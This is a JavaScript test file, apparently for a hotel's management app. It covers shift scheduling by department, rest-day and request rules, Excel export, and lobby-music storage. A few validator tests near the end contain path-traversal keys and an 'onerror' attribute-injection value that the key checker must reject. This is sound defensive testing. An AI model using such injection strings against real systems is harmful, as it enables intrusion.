    ok('obbligatori per reparto = gli stessi 10',    Object.values(TC_FOND_REP).flat().sort().join(), TC_FONDAMENTALI.slice().sort().join());
    const gg=['2026-12-07','2026-12-08'],pp=[{nome:'Rossi A.',rep:'fo'},{nome:'Verdi B.',rep:'hk'},{nome:'Neri C.',rep:'bkf'}];
    const cc={'Rossi A.|2026-12-07':'AG','Verdi B.|2026-12-07':'soul','Neri C.|2026-12-07':'BKF GALL','Verdi B.|2026-12-08':'SOUL N.','Neri C.|2026-12-08':'BKF SOUL'};
    ['CG','AC','CC','NG','NC'].forEach((c,k)=>{pp.push({nome:'F'+k,rep:'fo'});cc['F'+k+'|2026-12-07']=c;});
    const mr=_tcMancantiRep(cc,pp,gg);
    ok('Ricevimento lunedi\' completo: niente rosa',  mr.fo['2026-12-07'].length, 0);
    ok('Housekeeping lunedi\': manca SOUL N.',        mr.hk['2026-12-07'].join(), 'SOUL N.,PR/MS');
    ok('Breakfast lunedi\': manca BKF SOUL',          mr.bkf['2026-12-07'].join(), 'BKF SOUL');
    ok('Breakfast martedi\': manca BKF GALL',         mr.bkf['2026-12-08'].join(), 'BKF GALL');
    ok('Ricevimento martedi\': mancano tutti e 6',    mr.fo['2026-12-08'].length, 6);
    ok('Manutenzione e Amministrazione: mai rosa',   mr.mt===undefined&&mr.amm===undefined, true);
    ok('la colonna rosata e\' quella del reparto',    /tc-manca/.test(String(tcRender))&&/mrep\[rp\]/.test(String(tcRender)), true);
    // QM 02/12/2026: PR/MS ed EXTRA in Housekeeping, con il «non serve» del FOM
    (function(){
      const g='2026-12-09',P=[{nome:'Matarese A.',rep:'hk'},{nome:'Cavaliere L.',rep:'hk'},{nome:'EXTRA A.',rep:'hk'},{nome:'EXTRA R.',rep:'hk'},{nome:'Verdi B.',rep:'hk'}];
      const base={['Verdi B.|'+g]:'SOUL',['Matarese A.|'+g]:'SOUL N.'};
      const hk=c=>_tcMancantiRep(c,P,[g]).hk[g].join();
      ok('senza PR/MS: rosa',                        hk(base), 'PR/MS');
      ok('PR/MS scritto: bianco',                    hk(Object.assign({},base,{['Cavaliere L.|'+g]:'pr/ms'})), '');
      ok('«no PR/MS» del FOM: bianco',                hk(Object.assign({},base,{['~prms|'+g]:'NO'})), '');
      const rip=Object.assign({},base,{['Cavaliere L.|'+g]:'R',['~prms|'+g]:'NO'});
      ok('Cavaliere a riposo: serve un EXTRA',        /EXTRA/.test(hk(rip)), true);
      ok('Matarese in ferie: serve un EXTRA',         _tcHkInfo({['Matarese A.|'+g]:'FERIE'},P,g).extraServe, true);
      ok('Matarese in ferie, EXTRA R. al lavoro: bianco', hk({['Matarese A.|'+g]:'FERIE',['Verdi B.|'+g]:'SOUL',['EXTRA R.|'+g]:'SOUL N.',['~prms|'+g]:'NO'}), '');
      ok('EXTRA A. con un turno: bianco',             hk(Object.assign({},rip,{['EXTRA A.|'+g]:'200'})), '');
      ok('EXTRA A. a riposo non conta',               /EXTRA/.test(hk(Object.assign({},rip,{['EXTRA A.|'+g]:'R'}))), true);
      ok('«no EXTRA» basta da solo, anche senza PR/MS', hk(Object.assign({},base,{['Cavaliere L.|'+g]:'R',['~extra|'+g]:'NO'})), '');
      ok('«no EXTRA»: bianco anche senza SOUL (una fa SOUL e SOUL N.)', _tcMancantiRep({['Verdi B.|'+g]:'SOUL N.',['Matarese A.|'+g]:'R',['~extra|'+g]:'NO'},P,[g]).hk[g].length, 0);
      ok('giorno vuoto: nessun pulsante',                _tcHkPulsanti(_tcHkInfo({},P,g),g), '');
      ok('solo PR/MS manca: solo «no PR/MS»',            [/no PR\/MS/,/no EXTRA/].map(function(r){return r.test(_tcHkPulsanti(_tcHkInfo({['Verdi B.|'+g]:'SOUL',['Matarese A.|'+g]:'SOUL N.'},P,g),g));}).join(), 'true,false');
      ok('acceso resta per annullarlo',                  /✓ no PR\/MS/.test(_tcHkPulsanti(_tcHkInfo({['Verdi B.|'+g]:'SOUL',['Matarese A.|'+g]:'SOUL N.',['Cavaliere L.|'+g]:'PR/MS',['~prms|'+g]:'NO'},P,g),g)), true);
      ok('«no EXTRA» c\'e\' quando manca SOUL',          _tcHkPulsanti(_tcHkInfo({['Verdi B.|'+g]:'SOUL N.',['Cavaliere L.|'+g]:'PR/MS'},P,g),g).indexOf('no EXTRA')>=0, true);
      ok('«no EXTRA» verde: niente scritta «manca»',     /tc-manca-t/.test(_tcSezG('hk',g,{['Verdi B.|'+g]:'SOUL N.',['~extra|'+g]:'NO'},P,_tcMancantiRep({['Verdi B.|'+g]:'SOUL N.',['~extra|'+g]:'NO'},P,[g]))), false);
      ok('«no PR/MS» verde: niente scritta «manca»',     /tc-manca-t/.test(_tcSezG('hk',g,{['Verdi B.|'+g]:'SOUL N.',['~prms|'+g]:'NO'},P,_tcMancantiRep({['Verdi B.|'+g]:'SOUL N.',['~prms|'+g]:'NO'},P,[g]))), false);
      ok('nessuno verde: la scritta c\'e\'',               />SOUL[,<]/.test(_tcSezG('hk',g,{['Verdi B.|'+g]:'SOUL N.'},P,_tcMancantiRep({['Verdi B.|'+g]:'SOUL N.'},P,[g]))), true);
      ok('tutto a posto: niente «no EXTRA»',             _tcHkPulsanti(_tcHkInfo({['Verdi B.|'+g]:'SOUL N.',['Matarese A.|'+g]:'SOUL',['Cavaliere L.|'+g]:'PR/MS'},P,g),g).indexOf('no EXTRA')>=0, false);
      ok('«no PR/MS» da solo non toglie l\'EXTRA',      /EXTRA/.test(hk(Object.assign({},base,{['Cavaliere L.|'+g]:'R',['~prms|'+g]:'NO'}))), true);
      ok('«no EXTRA» del FOM: bianco',                hk(Object.assign({},rip,{['~extra|'+g]:'NO'})), '');
      ok('nessuno a riposo: EXTRA non serve',         _tcHkInfo(base,P,g).extraServe, false);
      ok('pulsante «no PR/MS» solo se manca PR/MS',   [_tcHkPulsanti(_tcHkInfo(base,P,g),g).indexOf('no PR/MS')>=0,_tcHkPulsanti(_tcHkInfo(Object.assign({},base,{['Verdi B.|'+g]:'PR/MS'}),P,g),g).indexOf('no PR/MS')>=0].join(), 'true,false');
      ok('la deroga non va nell\'Excel',                  (()=>{const l=[{id:'s|2026-12-07',tipo:'sett',lun:'2026-12-07',persone:[{nome:'Verdi B.',rep:'hk'}]}];_tcMettiCella(l,'2026-12-07','~prms','2026-12-09','NO');return _tcRigheSettimana(l[0],_tcCelle(l,'2026-12-07')).some(r=>r.celle.indexOf('NO')>=0);})(), false);
    })();
    ok('Maddaloni e Presta mai rosa',               _tcMaiRosa('Maddaloni M.')&&_tcMaiRosa('Presta P.')&&!_tcMaiRosa('Perez L.'), true);
    ok('mai rosa: niente data-p sulla riga',        /_tcMaiRosa\(nome\)\?'':/.test(String(tcRender)), true);
    // Persone: Ditta fuori, Anushka e Roberta → EXTRA A./EXTRA R.
    ok('Ditta fuori, EXTRA rinominati',             _tcSistemaPersone([{nome:'Anushka',rep:'hk'},{nome:'Ditta Nunzia',rep:'hk'},{nome:'Roberta',rep:'hk'}]).map(x=>x.nome).join(), 'EXTRA A.,EXTRA R.,Grasso E.');
    (function(){
      const l=[{id:'s|2026-12-07',tipo:'sett',lun:'2026-12-07',persone:[{nome:'Maddaloni M.',rep:'fo'},{nome:'Anushka',rep:'hk'},{nome:'Ditta Nunzia',rep:'hk'},{nome:'Basile G.',rep:'mt'}]}];
      _tcMettiCella(l,'2026-12-07','Anushka','2026-12-08','200');_tcMettiCella(l,'2026-12-07','Ditta Nunzia','2026-12-08','200');
      _tcMettiCella(l,'2026-12-07','Basile G.','2026-12-12','FERIE');
      _tcAggiornaSettimana(l,l[0]);const c=_tcCelle(l,'2026-12-07');
      ok('settimana gia\' in bozza: caselle di Anushka a EXTRA A.', c['EXTRA A.|2026-12-08']+'/'+(c['Anushka|2026-12-08']||''), '200/');
      ok('settimana gia\' in bozza: Ditta via',           Object.keys(c).some(k=>/^Ditta/.test(k)), false);
      ok('fissi: Maddaloni R la domenica',               c['Maddaloni M.|2026-12-13'], 'R');
      ok('fissi: Basile 9-17, sabato 9-14, domenica R',  [c['Basile G.|2026-12-07'],c['Basile G.|2026-12-11'],c['Basile G.|2026-12-13']].join(), '9-17,9-17,R');
      ok('fissi: non coprono quello gia\' scritto',      c['Basile G.|2026-12-12'], 'FERIE');
      ok('fissi: Grasso P, sabato e domenica R',         [c['Grasso E.|2026-12-07'],c['Grasso E.|2026-12-11'],c['Grasso E.|2026-12-12'],c['Grasso E.|2026-12-13']].join(), 'P,P,R,R');
      // settimana gia' in bozza col sabato di Grasso a P e la vecchia RICHIESTA FERIE
      _tcMettiCella(l,'2026-12-07','Grasso E.','2026-12-12','P');_tcMettiCella(l,'2026-12-07','Maddaloni M.','2026-12-09','RICHIESTA FERIE');
      _tcAggiornaV3(l,l[0]);const c3=_tcCelle(l,'2026-12-07');
      ok('v3: Grasso a riposo il sabato',                c3['Grasso E.|2026-12-12'], 'R');
      ok('v3: RICHIESTA FERIE → FERIE RICHIESTE',        c3['Maddaloni M.|2026-12-09'], 'FERIE RICHIESTE');
      ok('una volta sola (v2)',                          l[0].v2, 1);
    })();
    ok('settimana nuova: fissi scritti',            /_tcMettiFissi\(/.test(String(_tcNuovaSettimana)), true);
    ok('scrivendo il rosa si riaccende o si spegne',  /toggle\('tc-manca',mm\.length>0\)/.test(String(_tcAggiornaMancanti)), true);
    // Cosa manca scritto in chiaro sopra la colonna (02/12/2026: «no EXTRA» e colonna ancora rosa per SOUL)
    ok('cosa manca scritto in chiaro, senza «manca»', _tcMancaHtml(['SOUL','NG']), '<span class="tc-manca-t">SOUL, NG</span>');
    ok('niente da dire: niente scritta',             _tcMancaHtml([])+_tcMancaHtml(undefined), '');
    ok('Ricevimento: nell\'intestazione dei giorni',  /tc-testa-m" data-mp="fo"/.test(String(tcRender)), true);
    ok('Housekeeping e Breakfast: nella loro fascia',  /TC_FOND_REP\[gr\.k\]&&gr\.k!=='fo'/.test(String(tcRender))&&/tc-sez-g/.test(String(tcRender)), true);
    ok('Housekeeping: pulsanti e scritta insieme',   /no EXTRA[\s\S]*>SOUL</.test(_tcSezG('hk','2026-12-07',{'Verdi B.|2026-12-07':'SOUL N.'},[{nome:'Verdi B.',rep:'hk'}],{hk:{'2026-12-07':['SOUL']}})), true);
    ok('scrivendo si aggiorna la scritta',           /tc-testa-m/.test(String(_tcAggiornaMancanti))&&/_tcSezG\(/.test(String(_tcAggiornaMancanti)), true);
    ok('niente avviso sopra la griglia',             /tc-avviso|_tcAvvisoHtml/.test(String(tcRender)), false);
    ok('passandoci sopra: cosa manca',               _tcTitolo('','x'.length?['NG']:[]), 'Turni obbligatori mancanti: NG');
    ok('richiesta e mancanti insieme',               _tcTitolo('Riposo',['NG','NC']), 'Richiesta: Riposo — Turni obbligatori mancanti: NG, NC');
    // Reparti: niente «+ persona» nelle fasce, Housekeeping senza «e altri», Amministrazione per Grasso E.
    ok('niente + persona nelle fasce',               /tcAggiungiPersona\('/.test(String(tcRender)), false);
    ok('Housekeeping senza «e altri»',               JSON.stringify(TC_REPARTI).indexOf('altri'), -1);
    ok('Excel: HOUSEKEEPING senza «E ALTRI»',        /E ALTRI/.test(String(_tcRigheSettimana)), false);
    ok('Grasso E. e\' Amministrazione',               _tcReparto('Grasso E.'), 'amm');
    const ca=_tcConAmm([{nome:'Rossi A.',rep:'fo'}]);
    ok('Amministrazione aggiunta se manca',          ca.map(x=>x.nome+'/'+x.rep).join(','), 'Rossi A./fo,Grasso E./amm');
    ok('«Grasso Elena» non si duplica',               _tcConAmm([{nome:'Grasso Elena',rep:'hk'}]).map(x=>x.nome+'/'+x.rep).join(','), 'Grasso Elena/amm');
    ok('reparto scritto a parole',                   ['ric','House','colazione','manut','amm','boh'].map(t=>_tcRepartoDaTesto(t,'X')).join(','), 'fo,hk,bkf,mt,amm,');
    ok('Excel: sempre la settimana aperta, niente spunte (03/12/2026)', /s\.lun===_tcSett/.test(String(tcScaricaExcel))&&!/_tcExcel|tcExcelScelta/.test(String(tcScaricaExcel)+String(tcRender)), true);
    ok('Excel: il pulsante sta nella riga delle settimane',   /tc-chip-nuova[\s\S]{0,160}tc-scarica/.test(String(tcRender)), true);
    ok('Excel con buchi: si chiede prima',           /_tcMancantiRep\(/.test(String(tcScaricaExcel))&&/buchi\.length&&!\(await cqConferma\(/.test(String(tcScaricaExcel)), true);
  })();
  ok('salvataggio con la fusione a tre',             /_qmElencoSalva\(TC_KEY/.test(String(_tcScrivi))&&!/kvSet\(/.test(String(_tcScrivi)), true);
  ok('fra gli elenchi condivisi',                    QM_ELENCHI_CONDIVISI.hasOwnProperty('qm_turni_bozze'), true);
  ok('nel backup',                                   qmBackupChiavi(1).indexOf('qm_turni_bozze')>=0, true);
  ok('non e\' una chiave bg_ (senza PIN)',            /^bg_/.test(TC_KEY), false);
  ok('cambiando vista il salvataggio si anticipa',   /_tcAnticipa\(\)/.test(String(setView)), true);
  // Nomi delle richieste scritti per esteso
  ok('«Rossi Anna» e\' Rossi A.',                     _tcStessaPersona('Rossi A.','Rossi Anna'), true);
  ok('anche al contrario e in minuscolo',            _tcStessaPersona('Rossi A.','anna rossi'), true);
  ok('iniziale diversa: no',                         _tcStessaPersona('Rossi A.','Rossi Bruno'), false);
  ok('senza iniziale basta il nome',                 _tcStessaPersona('Anushka','Anushka'), true);
  var P=[{nome:'Rossi A.',rep:'fo'},{nome:'Verdi B.',rep:'bkf'}];
  var R=_tcRichieste([{nome:'Rossi Anna',preferenza:'Riposo',giornoRichiesto:'08/12/2026'},{nome:'Verdi Bice',preferenza:'Ferie',giornoRichiesto:'10/12/2026'},
                      {nome:'Rossi Anna',preferenza:'Chiusura',giornoRichiesto:'11/12/2026'},{nome:'Rossi Anna',preferenza:'Riposo',giornoRichiesto:'20/12/2026'}],'2026-12-07',P);
  ok('riposo → RIPOSO RICHIESTO',                    R['Rossi A.|2026-12-08'].codice, 'RIPOSO RICHIESTO');
  ok('ferie → FERIE RICHIESTE',                      R['Verdi B.|2026-12-10'].codice, 'FERIE RICHIESTE');
  ok('chiusura → CHIUSURA RICHIESTA',                R['Rossi A.|2026-12-11'].codice, 'CHIUSURA RICHIESTA');
  ok('RICHIESTO sempre in seconda posizione',        ['Apertura','RECEPTION APERTURA','Ferie','Riposo','Notte','Malattia','Turno'].map(_tcCodiceRichiesta).join(), 'APERTURA RICHIESTA,APERTURA RICHIESTA,FERIE RICHIESTE,RIPOSO RICHIESTO,NOTTE RICHIESTA,MALATTIA,TURNO RICHIESTO');
  ok('la richiesta lampeggia, un turno no',         [_tcRichiesto('RIPOSO RICHIESTO'),_tcRichiesto('ferie richieste'),_tcRichiesto('AC RICHIESTO'),_tcRichiesto('AC'),_tcRichiesto('R')].join(), 'true,true,true,false,false');
  ok('niente bordo rosso sulla casella',            /tc-chiesto/.test(String(tcRender)), false);
  ok('la scritta della richiesta lampeggia',        /_tcRichiesto\(v\)\?' tc-lampeggia'/.test(String(tcRender))&&/tc-lampeggia',_tcRichiesto\(v\)/.test(String(tcCella)), true);
  // Piu' richieste nello stesso giorno: si sceglie con la × (rifiuto), che vale anche in Preferenze
  var DUE=[{nome:'Rossi Anna',preferenza:'Riposo',giornoRichiesto:'09/12/2026',ts:'t1'},{nome:'Rossi Anna',preferenza:'Apertura',giornoRichiesto:'09/12/2026',ts:'t2'},{nome:'Rossi Anna',preferenza:'Riposo',giornoRichiesto:'09/12/2026',ts:'t3'}];
  var R2=_tcRichieste(DUE,'2026-12-07',P);
  ok('due richieste diverse: due scelte',           R2['Rossi A.|2026-12-09'].scelte.map(function(x){return x.codice;}).join(), 'RIPOSO RICHIESTO,APERTURA RICHIESTA');
  ok('due scelte: nessun codice scritto da solo',   R2['Rossi A.|2026-12-09'].codice, '');
  ok('stessa richiesta due volte: una scelta',      R2['Rossi A.|2026-12-09'].scelte[0].ids.length, 2);
  var LR=[];LR.push({id:'x|'+_tcReqId(DUE[1]),tipo:'rifiuto',reqid:_tcReqId(DUE[1])});
  var R3=_tcRichieste(DUE,'2026-12-07',P,_tcRifiuti(LR));
  ok('apertura rifiutata: resta il riposo',          R3['Rossi A.|2026-12-09'].codice, 'RIPOSO RICHIESTO');
  ok('rifiutata anche in Preferenze',                [_tcRifiutata(DUE[1],_tcRifiuti(LR)),_tcRifiutata(DUE[0],_tcRifiuti(LR))].join(), 'true,false');
  ok('Preferenze: la riga dice RIFIUTATA',           /_tcRifiutata\(r,rif\)/.test(String(turniPrefRender))&&/RIFIUTATA/.test(String(turniPrefRender)), true);
  ok('la × solo con piu\' richieste',                /q&&q\.scelte\.length>1\?/.test(String(tcRender)), true);
  ok('il rifiuto si salva e scrive quella rimasta',  /tipo:'rifiuto'/.test(String(tcRifiuta))&&/_tcAutoRichieste\(/.test(String(tcRifiuta)), true);
  // Richieste inserite in automatico, una volta sola
  (function(){
    var PP=[{nome:'Rossi A.',rep:'fo'}],L2=[{id:'s|2026-12-07',tipo:'sett',lun:'2026-12-07',persone:PP}];
    var RQ=[{nome:'Rossi Anna',preferenza:'Riposo',giornoRichiesto:'08/12/2026',ts:'a1'}];
    var q=_tcRichieste(RQ,'2026-12-07',PP);
    ok('richiesta nuova: scritta da sola',          [_tcAutoRichieste(L2,'2026-12-07',q),_tcCelle(L2,'2026-12-07')['Rossi A.|2026-12-08']].join(), '1,RIPOSO RICHIESTO');
    _tcMettiCella(L2,'2026-12-07','Rossi A.','2026-12-08','');
    ok('svuotata dal FOM: non torna',               [_tcAutoRichieste(L2,'2026-12-07',q),_tcCelle(L2,'2026-12-07')['Rossi A.|2026-12-08']||''].join(), '0,');
    var L3=[{id:'s|2026-12-07',tipo:'sett',lun:'2026-12-07',persone:PP}];_tcMettiCella(L3,'2026-12-07','Rossi A.','2026-12-08','AC');
    ok('casella gia\' scritta: non si tocca',        [_tcAutoRichieste(L3,'2026-12-07',q),_tcCelle(L3,'2026-12-07')['Rossi A.|2026-12-08']].join(), '1,AC');
    var q2=_tcRichieste(RQ.concat([{nome:'Rossi Anna',preferenza:'Apertura',giornoRichiesto:'08/12/2026',ts:'a2'}]),'2026-12-07',PP),L4=[{id:'s|2026-12-07',tipo:'sett',lun:'2026-12-07',persone:PP}];
    ok('piu\' richieste: niente finche\' non si sceglie', [_tcAutoRichieste(L4,'2026-12-07',q2),_tcCelle(L4,'2026-12-07')['Rossi A.|2026-12-08']||''].join(), '0,');
    ok('in automatico anche aprendo la settimana',   /_tcAutoRichieste\(l,_tcSett,req\)/.test(String(tcRender)), true);
    ok('niente pulsante Inserisci richieste',        typeof tcInserisciRichieste==='undefined'&&!/Inserisci richieste/.test(String(tcRender)), true);
  })();
  // Caselle come in Excel: frecce sempre, Invio scende, Canc svuota la selezione
  ok('frecce: destra e sinistra sempre',            /el\.selectionStart===0&&el\.selectionEnd===0\)dc/.test(String(tcTasto)), false);
  ok('Invio scende, Maiusc+Invio sale',              /k==='Enter'\)dr=ev\.shiftKey\?-1:1/.test(String(tcTasto)), true);
  ok('Canc svuota tutte le selezionate',             /k==='Delete'\|\|k==='Backspace'/.test(String(tcTasto))&&/_tcSelezionate\(\)/.test(String(tcTasto)), true);
  ok('selezione con Maiusc, trascinando',            /onmousedown="tcGiu\(event,this\)" onmouseover="tcSopra\(this\)"/.test(String(tcRender)), true);
  ok('niente pulsante Copia la settimana prima',    typeof tcCopiaPrecedente==='undefined'&&!/Copia la settimana/.test(String(tcRender)), true);
  ok('fuori settimana: niente',                      !!R['Rossi A.|2026-12-20'], false);
  var L=[];
  ok('settimana nuova con le richieste scritte',     _tcNuovaSettimana(L,'2026-12-07',P,R)&&JSON.stringify(_tcCelle(L,'2026-12-07')), '{"Rossi A.|2026-12-08":"RIPOSO RICHIESTO","Verdi B.|2026-12-10":"FERIE RICHIESTE","Rossi A.|2026-12-11":"CHIUSURA RICHIESTA"}');
  ok('non si crea due volte',                        _tcNuovaSettimana(L,'2026-12-07',P,{}), false);
  _tcMettiCella(L,'2026-12-07','Rossi A.','2026-12-07','p');
  ok('il codice si scrive maiuscolo',                _tcCelle(L,'2026-12-07')['Rossi A.|2026-12-07'], 'P');
  _tcMettiCella(L,'2026-12-07','Rossi A.','2026-12-07','');
  ok('casella svuotata: il record si toglie',        L.some(function(x){return x.id==='c|2026-12-07|Rossi A.|2026-12-07';}), false);
  _tcMettiCella(L,'2026-12-07','Rossi A.','2026-12-09','AC');
  _tcNuovaSettimana(L,'2026-12-14',P,{});
  ok('rosso per riposi e ferie, non per i turni chiesti', [_tcTipo('R'),_tcTipo('RIPOSO RICHIESTO'),_tcTipo('R RICHIESTO'),_tcTipo('FERIE'),_tcTipo('FERIE RICHIESTE'),_tcTipo('P'),_tcTipo('APERTURA RICHIESTA'),_tcTipo('AC RICHIESTO')].join(), 'riposo,riposo,riposo,ferie,ferie,,,');
  // Excel: righe come il modello e file che si apre (zip con i fogli giusti)
  var s=_tcSettimane(L)[0];
  var r=_tcRigheSettimana(s,_tcCelle(L,s.lun));
  ok('intestazione RICEVIMENTO e giorni',            r[0].celle.join('|'), 'RICEVIMENTO|LUN\n07/12|MAR\n08/12|MER\n09/12|GIO\n10/12|VEN\n11/12|SAB\n12/12|DOM\n13/12');
  ok('il breakfast parte con la riga spessa',        r.filter(function(x){return x.celle[0]==='Verdi B.';})[0].sep, true);
  var x=_tcFoglioXml(r);
  // Verdi e' la prima del breakfast: richiesta in rosso SENZA grassetto (4) con la riga spessa sopra (+7) = 11.
  ok('ferie richieste: rosso, niente grassetto',     /<c r="E\d+" s="11" t="inlineStr"><is><t xml:space="preserve">FERIE RICHIESTE/.test(x), true);
  ok('FERIE vere: rosso grassetto',                  /s="5" t="inlineStr"><is><t xml:space="preserve">FERIE</.test(_tcFoglioXml([{tipo:'riga',celle:['Verdi B.','FERIE','','','','','','']}])), true);
  ok('intestazione della pagina: Ricevimento',       /<th class="tc-nome">Ricevimento<\/th>/.test(String(tcRender)), true);
  // Colonne larghe quanto il contenuto
  var lg=_tcLarghezze([{tipo:'testa',celle:['RICEVIMENTO','LUN\n07/12','MAR\n08/12','','','','','']},{tipo:'sez',celle:['HOUSEKEEPING E UNA FASCIA LUNGHISSIMA']},{tipo:'riga',celle:['Rossi A.','APERTURA RICHIESTA','P','','','','','']}]);
  ok('Excel: giorni tutti larghi uguali',          lg.slice(1).every(function(x){return x===lg[1];})&&lg[1]>=20, true);
  ok('Excel: la fascia non allarga la prima colonna', lg[0]<20, true);
  ok('Excel: larghezze nel foglio',                  new RegExp('<col min="2" max="2" width="'+lg[1]+'"').test(_tcFoglioXml([{tipo:'testa',celle:['RICEVIMENTO','LUN\n07/12','MAR\n08/12','','','','','']},{tipo:'riga',celle:['Rossi A.','APERTURA RICHIESTA','P','','','','','']}])), true);
  ok('pagina: colonna larga quanto il codice',       [_tcLargCol(['P','']),_tcLargCol(['APERTURA RICHIESTA','P'])].join(), '6,23');
  ok('pagina: si allarga scrivendo, tutte insieme',  /_tcAdatta\(\)/.test(String(tcCella))&&/tutte\.forEach\(x=>\{x\.style\.width=w\+'px'/.test(String(_tcAdatta)), true);
  ok('pagina: misurata dopo il disegno',             /box\.innerHTML=h;\s*try\{_tcAdatta\(\);/.test(String(tcRender)), true);
  ok('pagina: una larghezza per tutti i giorni',     /larg=giorni\.map\(\(\)=>largUna\)/.test(String(tcRender)), true);
  ok('un turno normale non e\' rosso',               /<c r="D\d+" s="3" t="inlineStr"><is><t xml:space="preserve">AC/.test(x), true);
  ok('testi protetti nell\'XML',                      _tcX('A<b>&"'), 'A&lt;b&gt;&amp;&quot;');
  var z=_tcXlsx(_tcSettimane(L),L),txt=new TextDecoder().decode(z);
  ok('un foglio per settimana',                      (txt.match(/<sheet name="/g)||[]).length, 2);
  ok('nomi dei fogli senza barre',                   /<sheet name="07\.12 - 13\.12"/.test(txt), true);
  ok('e\' uno zip (PK)',                              z[0]===0x50&&z[1]===0x4b, true);
})();

// Riposi alternati forzati (QM, 05/12/2026): Ruggiero B. 2 riposi nella settimana del 07/12/2026,
// poi 2-1-2-1 qualunque cosa abbia fatto la settimana prima. Gli altri con la regola solita.
sez('Nuovo turno: riposi alternati forzati di Ruggiero B. dal 07/12/2026');
(function () {
  var pers = [{ nome: 'Ruggiero B.', rep: 'fo' }, { nome: 'Rossi Z.', rep: 'fo' }];
  var due = { 'Ruggiero B.': ['R', 'R', 'AC', 'AC', 'AC', 'AC', 'AC'], 'Rossi Z.': ['R', 'R', 'AC', 'AC', 'AC', 'AC', 'AC'] };
  var uno = { 'Ruggiero B.': ['R', 'AC', 'AC', 'AC', 'AC', 'AC', 'AC'], 'Rossi Z.': ['R', 'AC', 'AC', 'AC', 'AC', 'AC', 'AC'] };
  var s = function (lun, prima) { return _tcRiposiFo(pers, {}, _tcGiorni(lun), prima); };
  ok('07/12: Ruggiero 2 riposi anche se la settimana prima ne ha fatti 2', s('2026-12-07', due)['Ruggiero B.'].serve, 2);
  ok('07/12: gli altri con la regola solita (prima 2 → 1)',                s('2026-12-07', due)['Rossi Z.'].serve, 1);
  ok('14/12: Ruggiero 1 anche se la settimana prima ne ha fatto 1',       s('2026-12-14', uno)['Ruggiero B.'].serve, 1);
  ok('21/12: di nuovo 2, poi 28/12 uno',                                   [s('2026-12-21', due)['Ruggiero B.'].serve, s('2026-12-28', uno)['Ruggiero B.'].serve].join(), '2,1');
  ok('prima del 07/12 la regola solita',                                   s('2026-11-30', uno)['Ruggiero B.'].serve, 2);
  ok('il pallino dice «riposi alternati»',                                 /riposi alternati dal 07\/12\/2026/.test(_tcRipHtml(s('2026-12-14', uno)['Ruggiero B.'])), true);
})();

// Musica lobby (06/12/2026): MP3 nello spazio file R2, due lettori di Compass, ripresa al secondo.
// (Il lettore di Suno del 05/12 è stato tolto: a pagina nascosta Chrome non lo faceva ripartire.)
sez('Musica lobby: MP3 nello spazio file, due lettori, ripresa dopo un ricaricamento');
ok('durata in minuti',                               _musTempo(227) + ' ' + _musTempo(0) + ' ' + _musTempo(3600), '3:47 0:00 60:00');
ok('in fila senza casuale',                          _musFaiOrdine(5, 2, false, function () { return 0; }).join(), '0,1,2,3,4');
ok('casuale: parte dal brano scelto, li tiene tutti', (function () { var o = _musFaiOrdine(6, 3, true, function () { return 0.3; }); return o[0] + '|' + o.slice().sort().join(); })(), '3|0,1,2,3,4,5');
ok('casuale: mescola davvero',                       _musFaiOrdine(6, 0, true, function () { return 0; }).join() !== '0,1,2,3,4,5', true);
ok('dopo l\'ultimo si ricomincia',                    _musVicino([4, 1, 0], 0, 1) + ',' + _musVicino([4, 1, 0], 4, -1) + ',' + _musVicino([4, 1, 0], 9, 1), '4,0,4');
ok('Worker: chiave del brano dal nome e dalla dimensione', musicaChiave('Soul Art Hotel (1)', 4123456) + '|' + musicaChiave('Caffè à la Toledo', 9) + '|' + musicaChiave('', 3), 'brani/soul-art-hotel-1-4123456.mp3|brani/caffe-a-la-toledo-9.mp3|brani/brano-3.mp3');
ok('chiave: Compass e Worker con la stessa regola',  [_musChiaveOk(musicaChiave('Lobby 03', 5)), musicaChiaveValida(musicaChiave('Lobby 03', 5)), _musChiaveOk('../qm_turni'), musicaChiaveValida('brani/../x-1.mp3'), _musChiaveOk('brani/x-1.mp3" onerror="x')].join(), 'true,true,false,false,false');
ok('Worker: titolo pulito',                          [musicaTitolo('a\u0007b'), musicaTitolo(''), musicaTitolo('brani/lobby-03-4123.mp3'), musicaTitolo(new Array(200).join('x')).length].join('|'), 'ab|Senza titolo|lobby-03|120');
ok('Worker: durata solo se sensata',                 [musicaDurata(227.4), musicaDurata(-1), musicaDurata('x'), musicaDurata(99999)].join(), '227,0,0,0');
ok('Worker: si accettano solo MP3 e M4A',           [musicaFormato([0x49, 0x44, 0x33, 4]), musicaFormato([0xFF, 0xFB, 0x90]), musicaFormato([0, 0, 0, 0x20, 0x66, 0x74, 0x79, 0x70, 0x4D]), musicaFormato([0x3C, 0x68, 0x74, 0x6D, 0, 0, 0, 0]), musicaFormato([])].join(), 'mp3,mp3,m4a,,');
ok('M4A: chiave, titolo e file accettati',           [musicaChiave('Lobby', 9, 'm4a'), musicaChiaveValida('brani/lobby-9.m4a'), _musChiaveOk('brani/lobby-9.m4a'), _musChiaveOk('brani/lobby-9.wav'), musicaTitolo('brani/lobby-9.m4a'), _musFileAudio({ name: 'Lobby.M4A' }), _musFileAudio({ name: 'x.wav', type: 'audio/wav' }), _musFileAudio({ name: 'senza', type: 'audio/mp4' })].join(), 'brani/lobby-9.m4a,true,true,false,lobby,true,false,true');
ok('Worker: /musica solo col lasciapassare di Compass', /url\.pathname === '\/musica' \|\| url\.pathname\.startsWith\('\/musica\/'\)\) \{\s*(?:const|var) passM[^\n]*\n\s*if \(!\(await verificaPass\(env, passM\)\)\) return json\(\{ ok: false, error: 'Accesso non autorizzato' \}, 401\);/.test(String(_workerFetch.fetch)), true);
ok('Worker: senza spazio R2 lo dice, non si rompe',  /if \(!env\.MUSICA\) return json\(\{ ok: false[^}]*\}, 503\)/.test(String(_workerFetch.fetch)), true);
ok('Copia su R2: fresca = verde con le chiavi',         (function () { var q = _qmR2Stato({ ok: true, quando: new Date(1e12).toISOString(), chiavi: 272 }, 1e12 + 3600000); return q.col + '|' + q.sotto; })(), 'green|272 chiavi');
ok('Copia su R2: vecchia di 31 ore = ambra',           _qmR2Stato({ ok: true, quando: new Date(1e12).toISOString(), chiavi: 5 }, 1e12 + 31 * 3600000).col, 'amber');
ok('Copia su R2: fallita = rossa con il motivo',       (function () { var q = _qmR2Stato({ ok: false, quando: 'x', errore: 'Elenco incompleto' }, 1e12); return q.col + '|' + q.sotto; })(), 'red|Elenco incompleto');
ok('Copia su R2: mai fatta = ambra, Worker muto = non giudica', _qmR2Stato({}, 1e12).col + ',' + _qmR2Stato(null, 1e12).col, 'amber,grey');
